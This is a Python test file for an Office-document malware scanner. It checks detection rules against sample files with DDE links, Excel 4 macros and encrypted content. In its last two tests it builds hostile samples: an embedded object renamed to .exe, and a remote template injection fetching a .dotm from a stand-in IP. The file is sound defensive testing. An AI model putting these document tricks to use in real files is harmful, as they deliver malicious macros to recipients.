"""Office detection against real documents (tests/fixtures/office, from the oletools test corpus)."""

from __future__ import annotations

import io
import zipfile
from pathlib import Path

import pytest

from guardscan.config import ScanConfig
from guardscan.context import FileContext
from guardscan.engine import Scanner

pytest.importorskip("oletools")
OFFICE = Path(__file__).parent / "fixtures" / "office"


@pytest.fixture(scope="module")
def scanner(tmp_path_factory: pytest.TempPathFactory) -> Scanner:
    return Scanner(ScanConfig(root=OFFICE, data_dir=tmp_path_factory.mktemp("home")))


def _scan(scanner: Scanner, name: str, data: bytes | None = None) -> dict[str, str]:
    data = (OFFICE / name).read_bytes() if data is None else data
    return {f.rule_id: f.severity.value for f in scanner.content_findings(FileContext(Path(name), name, data))}


@pytest.mark.parametrize(
    ("name", "rule", "severity"),
    [
        ("dde-test.docx", "GS-DOC-004", "high"),
        ("excel4_sample_macro.xls", "GS-DOC-001", "high"),
        ("excel4_sample_macro.xlsm", "GS-DOC-006", "high"),
        ("encrypted.docx", "GS-DOC-008", "low"),
        # macros wired to button/tab events (user action) with only weak olevba indicators
        ("oleform-PR314.docm", "GS-DOC-003", "low"),
    ],
)
def test_real_office_documents(scanner: Scanner, name: str, rule: str, severity: str) -> None:
    assert _scan(scanner, name).get(rule) == severity


def test_embedded_text_file_is_clean_but_embedded_program_is_flagged(scanner: Scanner) -> None:
    assert not [r for r, s in _scan(scanner, "embedded-simple-2007.docx").items() if s != "info"]
    out = io.BytesIO()
    with zipfile.ZipFile(OFFICE / "embedded-simple-2007.docx") as src, zipfile.ZipFile(out, "w") as dst:
        for info in src.infolist():
            data = src.read(info)
            if info.filename == "word/embeddings/oleObject1.bin":
                data = data.replace(b"simple-text-file.txt", b"simple-text-file.exe")  # same length: valid OLE
            dst.writestr(info, data)
    assert _scan(scanner, "renamed.docx", out.getvalue()).get("GS-DOC-007") == "high"


def test_remote_template_injection(scanner: Scanner) -> None:
    out = io.BytesIO()
    rels = (
        '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r1" '
        'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
        'Target="http://203.0.113.9/t.dotm" TargetMode="External"/></Relationships>'
    )
    with zipfile.ZipFile(OFFICE / "dde-test.docx") as src, zipfile.ZipFile(out, "w") as dst:
        for info in src.infolist():
            dst.writestr(info, src.read(info))
        dst.writestr("word/_rels/settings.xml.rels", rels)
    assert _scan(scanner, "tmpl.docx", out.getvalue()).get("GS-DOC-005") == "high"
